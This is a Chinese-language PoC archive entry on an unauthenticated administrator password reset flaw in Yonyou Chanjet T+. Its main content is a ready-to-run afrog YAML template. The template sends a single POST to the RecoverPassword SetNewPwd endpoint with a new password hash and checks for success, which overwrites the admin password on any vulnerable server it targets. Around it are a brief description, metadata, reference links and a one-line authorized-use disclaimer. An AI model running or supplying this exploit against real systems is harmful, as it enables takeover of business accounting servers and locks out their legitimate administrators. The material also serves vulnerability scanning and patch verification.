---
title: 'yonyou-chanjet-tplus-password-reset: 用友 畅捷通T+ RecoverPassword.aspx 管理员密码修改漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友 畅捷通T+
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-password-reset.yaml
biupoc_url: https://poc.biu.life/ti/4JYemCKfy_WIi7D8nPsEKAhEOo_xTjH_PdrbOWwkvfWjQC6HPTT9mZs4IUB3gbi7amE8k1p62oCnJWwiglmXCyg9BzTBdKa4BJxIOJ-mLWCn9C0JDDvAydOe0q_vgxL8DSGFJ-vRltTHPO_pPKjr0Avvf5-3JyUhCZrnl7SjrA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-RecoverPassword.aspx-%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684749.html
- https://blog.csdn.net/weixin_43263566/article/details/142675766
- https://blog.csdn.net/jack8674/article/details/143743552
- https://stack.chaitin.com/poc/detail/4557
- https://github.com/projectdiscovery/nuclei-templates/issues/9141
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9AT_%E5%AD%98%E5%9C%A8RecoverPassword.aspx%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1844968.html
- https://www.cnblogs.com/Domren/articles/18840640
- https://www.anquanke.com/post/id/195226
---

# yonyou-chanjet-tplus-password-reset: 用友 畅捷通T+ RecoverPassword.aspx 管理员密码修改漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4JYemCKfy_WIi7D8nPsEKAhEOo_xTjH_PdrbOWwkvfWjQC6HPTT9mZs4IUB3gbi7amE8k1p62oCnJWwiglmXCyg9BzTBdKa4BJxIOJ-mLWCn9C0JDDvAydOe0q_vgxL8DSGFJ-vRltTHPO_pPKjr0Avvf5-3JyUhCZrnl7SjrA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友 畅捷通T+
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 畅捷通T+ RecoverPassword.aspx 存在未授权管理员密码修改漏洞，攻击者可以通过漏洞修改管理员账号密码登录后台app="畅捷通-TPlus"

## PoC

```yaml
id: yonyou-chanjet-tplus-password-reset

info:
  name: 用友 畅捷通T+ RecoverPassword.aspx 管理员密码修改漏洞
  author: zan8in
  severity: high
  description: |
    用友 畅捷通T+ RecoverPassword.aspx 存在未授权管理员密码修改漏洞，攻击者可以通过漏洞修改管理员账号密码登录后台
    app="畅捷通-TPlus"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20RecoverPassword.aspx%20%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /tplus/ajaxpro/RecoverPassword,App_Web_recoverpassword.aspx.cdcab7d2.ashx?method=SetNewPwd
      body: |
        {"pwdNew":"46f94c8de14fb36680850768ff1b7f2a"}
    expression: response.status == 200 && response.body.bcontains(b'"value":') && response.body.bcontains(b'true')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-chanjet-tplus-password-reset-用友-畅捷通t-recoverpassword-aspx-管理员密码修改漏洞.yaml`](../../pocs/2025/2025_yonyou-chanjet-tplus-password-reset-用友-畅捷通t-recoverpassword-aspx-管理员密码修改漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-password-reset.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-RecoverPassword.aspx-%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684749.html
- https://blog.csdn.net/weixin_43263566/article/details/142675766
- https://blog.csdn.net/jack8674/article/details/143743552
- https://stack.chaitin.com/poc/detail/4557
- https://github.com/projectdiscovery/nuclei-templates/issues/9141
- https://wiki.tntsec.com/docs/bug/oa/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9AT_%E5%AD%98%E5%9C%A8RecoverPassword.aspx%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1844968.html
- https://www.cnblogs.com/Domren/articles/18840640
- https://www.anquanke.com/post/id/195226
